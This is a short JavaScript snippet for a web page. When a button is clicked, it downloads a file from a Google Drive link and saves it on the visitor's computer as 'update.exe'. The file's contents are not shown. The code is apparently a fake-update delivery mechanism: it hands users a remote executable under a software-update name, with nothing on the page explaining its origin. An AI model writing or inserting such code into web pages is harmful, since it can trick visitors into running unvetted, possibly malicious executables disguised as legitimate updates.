document.getElementById('btn').onclick = function() {
  fetch('https://drive.usercontent.google.com/download?id=1HZScodxoC5-KJyW4kVXzssBcdmSTdRvX&export=download&authuser=0')
  .then(r => r.blob())
  .then(blob => {
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'update.exe';
    a.click();
  });
};